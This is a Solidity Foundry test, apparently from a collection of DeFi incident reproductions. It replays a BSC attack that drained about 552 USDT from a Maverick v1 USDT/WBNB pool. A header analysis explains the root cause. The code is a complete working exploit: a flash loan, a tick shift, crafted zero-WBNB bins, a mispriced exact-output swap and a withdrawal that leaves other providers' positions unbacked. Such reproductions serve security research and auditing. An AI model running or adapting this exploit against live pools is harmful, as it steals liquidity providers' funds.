// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~552 USDT (all the USDT the pool held; the attacker kept 546.45 USDT and 0.0106 WBNB, the WBNB cost it 5.52 USDT)
// Attacker : https://bscscan.com/address/0x24f7cb02b1ff8adbdcd4b7f56cee179d2b131c1e
// Attack Contract : https://bscscan.com/address/0xe6a52ebe3a6d4a3f3c7d53a51fd01aa65716d3f1 (created by the attack tx; its constructor ran the attack through a helper 0x797abac8a7970307b7d4a2b77e05c87056fd7532)
// Vulnerable Contract : https://bscscan.com/address/0xaa35220cb1aeb447f5a400c3d5a64d227c319601
// Attack Tx : https://bscscan.com/tx/0x63d1605495f9fe0c787523ce58e6432b88e3995ba9acd7b109f20f3ee5fca12c

// @Info
// Vulnerable Contract Code : https://bscscan.com/address/0xaa35220cb1aeb447f5a400c3d5a64d227c319601#code (unverified Maverick v1 USDT/WBNB pool)
// Related incident : this is a follow-up transaction 39 minutes after the Maverick incident reported by TenArmor
// (https://x.com/TenArmorAlert/status/2128747347668799779, BSC tx 0x8283bcf77d48ff40b00fd9c5e26e77796515217b531a8cbd78d114c3e34b5b73),
// on a different pool. The two incidents are not claimed to share a root cause.

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133222772788838461
// The pool is a Maverick v1 pool (its addLiquidity, swap, removeLiquidity and binPositions functions and callbacks match by
// selector; position NFT 0x23aeaf001e5df9d7410ee6c6916f502b7ac8e9d0). Its active tick is 774 while the other liquidity
// providers' 552 USDT sits in bins at ticks 264-303, which a swap cannot reach. The attacker flash-borrows 2,318.29 USDT
// from Moolah, swaps 5.52 USDT to WBNB on PancakeSwap, moves the tick from 774 to 778 with a tiny add/swap/remove
// (0.000213 WBNB in one bin), then deposits four bins at tick 778 (kinds 0-3) with the pool's whole USDT balance each
// (551.97 USDT). The kind-0 bin takes 1 wei of WBNB; the other three are sized 1000 wei of USDT smaller and 100 wei of
// WBNB, which leaves them with 0 WBNB. A WBNB-in exact-output swap for 1,103.95 USDT (twice the deposit) pays out 2 x 552
// USDT but debits only the kind-0 bin: the three 0-WBNB bins keep their full USDT. Removing the four bins returns
// 3 x 552 USDT, so the attack gets 552 USDT more than it put in, and the 0.00022 WBNB the swap cost comes back from the
// kind-0 bin. The pool's USDT balance drops to 0 while the other providers' bins still record their USDT: their positions
// are no longer backed. The transaction was a contract creation by the EOA; here the test contract plays the attack
// contract. The attack contract held nothing before and sent all it ended with to the EOA: 546,452,867,825,748,270,997
// USDT and 10,593,589,521,154,458 WBNB (the two Transfer logs to the EOA; the USDT is the 551,972,593,763,382,091,916
// the pool lost minus the 5,519,725,937,633,820,919 spent on the WBNB). The USDT gain matches to the wei. The WBNB the
// 5.52 USDT buys on the PancakeSwap USDT/WBNB pair depends on that pair's state, which transaction 45 of the same block
// (0x74cf5bbabada8c25716cfe84cdbeebb8207fe0d388ce522e1e1cc62f2a18dfb0) changed before the attack (index 56). The test forks
// at block 137,297,981 and foundry's fork at the transaction hash did not reproduce that change either, so the replay
// buys 10,593,588,000,637,560 WBNB, 1,520,516,898 wei less than the real 10,593,589,521,154,458; the test asserts the
// replayed value.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMaverickPool {
    struct AddLiquidityParams {
        uint8 kind;
        int32 pos;
        bool isDelta;
        uint128 deltaA;
        uint128 deltaB;
    }

    struct RemoveLiquidityParams {
        uint128 binId;
        uint128 amount;
    }

    function addLiquidity(uint256 tokenId, AddLiquidityParams[] calldata params, bytes calldata data)
        external
        returns (uint256, uint256, bytes memory);
    function removeLiquidity(address recipient, uint256 tokenId, RemoveLiquidityParams[] calldata params)
        external
        returns (uint256, uint256, bytes memory);
    function swap(
        address recipient,
        uint256 amount,
        bool tokenAIn,
        bool exactOutput,
        uint256 sqrtPriceLimit,
        bytes calldata data
    ) external returns (uint256, uint256);
    function binPositions(int32 tick, uint256 kind) external view returns (uint128);
}

interface IPosition {
    function mint(address to) external returns (uint256);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

contract MaverickBinPool_exp is BaseTestWithBalanceLog {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955); // tokenA
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c); // tokenB
    IMaverickPool constant POOL = IMaverickPool(0xAa35220cB1AEb447F5a400c3d5a64D227C319601);
    IPosition constant POSITION = IPosition(0x23Aeaf001E5DF9d7410EE6C6916f502b7aC8e9D0);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);

    uint256 constant LOAN = 2_318_285_893_806_204_786_047;
    uint256 constant USDT_IN = 5_519_725_937_633_820_919; // USDT swapped to WBNB on PancakeSwap
    uint256 constant WBNB_MIN = 2_759_862_968_816_910;
    uint128 constant POOL_USDT = 551_972_593_763_382_091_916; // the pool's whole USDT balance
    int32 constant TICK_BEFORE = 774;
    int32 constant TICK = 778;

    function setUp() public {
        vm.createSelectFork("bsc", 137_297_982 - 1);
        fundingToken = address(USDT);
        vm.label(address(USDT), "USDT");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(POOL), "MaverickV1 USDT/WBNB Pool");
        vm.label(address(POSITION), "MaverickV1 Position");
        vm.label(address(MOOLAH), "Moolah");
        vm.label(address(ROUTER), "PancakeRouterV2");
    }

    function testExploit() public balanceLog {
        uint256 usdtBefore = USDT.balanceOf(address(this));
        uint256 wbnbBefore = WBNB.balanceOf(address(this));

        MOOLAH.flashLoan(address(USDT), LOAN, "");
        USDT.approve(address(MOOLAH), 0);

        uint256 usdtGain = USDT.balanceOf(address(this)) - usdtBefore;
        uint256 wbnbGain = WBNB.balanceOf(address(this)) - wbnbBefore;
        emit log_named_decimal_uint("attacker USDT profit", usdtGain, 18);
        emit log_named_decimal_uint("attacker WBNB profit", wbnbGain, 18);
        assertEq(usdtGain, 546_452_867_825_748_270_997);
        assertEq(wbnbGain, 10_593_588_000_637_560); // real: 10_593_589_521_154_458, see the header
    }

    function onMoolahFlashLoan(uint256 assets, bytes calldata) external {
        // 1. Buy 0.0106 WBNB with 5.52 USDT on PancakeSwap.
        USDT.approve(address(ROUTER), USDT_IN);
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(USDT), address(WBNB));
        ROUTER.swapExactTokensForTokens(USDT_IN, WBNB_MIN, path, address(this), block.timestamp);
        USDT.approve(address(ROUTER), 0);

        // 2. Move the pool's tick from 774 to 778: add 0.000213 WBNB in one bin, swap against it, remove it.
        uint256 tokenId = POSITION.mint(address(this));
        add(tokenId, 0, 0, 212_763);
        POOL.swap(address(this), 212_763, true, true, 0, abi.encode(uint256(1)));
        remove(tokenId, 1);

        // 3. Four bins at tick 778 holding the pool's whole USDT balance each. Kind 0 takes 1 wei of WBNB; kinds 1-3 are
        // 1000 wei smaller and take none.
        add(tokenId, 0, POOL_USDT, 1);
        add(tokenId, 1, POOL_USDT - 1000, 100);
        add(tokenId, 2, POOL_USDT - 1000, 100);
        add(tokenId, 3, POOL_USDT - 1000, 100);

        // 4. Buy twice the deposit with WBNB (0.00022 WBNB), then withdraw the four bins.
        POOL.swap(address(this), 1_103_945_187_526_764_183_832, false, true, 0, abi.encode(uint256(0)));
        remove(tokenId, 4);

        USDT.approve(address(MOOLAH), assets);
    }

    function add(uint256 tokenId, uint8 kind, uint128 a, uint128 b) internal {
        IMaverickPool.AddLiquidityParams[] memory p = new IMaverickPool.AddLiquidityParams[](1);
        p[0] = IMaverickPool.AddLiquidityParams(kind, TICK, false, a, b);
        POOL.addLiquidity(tokenId, p, "");
    }

    // Removes the bins at tick 778 of kinds 0..n-1 completely.
    function remove(uint256 tokenId, uint256 n) internal {
        IMaverickPool.RemoveLiquidityParams[] memory p = new IMaverickPool.RemoveLiquidityParams[](n);
        for (uint256 k; k < n; k++) {
            p[k] = IMaverickPool.RemoveLiquidityParams(POOL.binPositions(TICK, k), type(uint128).max);
        }
        POOL.removeLiquidity(address(this), tokenId, p);
    }

    function addLiquidityCallback(uint256 amountA, uint256 amountB, bytes calldata) external {
        if (amountA > 0) USDT.transfer(msg.sender, amountA);
        if (amountB > 0) WBNB.transfer(msg.sender, amountB);
    }

    function swapCallback(uint256 amountToPay, uint256, bytes calldata data) external {
        // data is 1 for the tick-moving swap (pays USDT) and 0 for the main swap (pays WBNB)
        if (abi.decode(data, (uint256)) == 1) USDT.transfer(msg.sender, amountToPay);
        else WBNB.transfer(msg.sender, amountToPay);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}
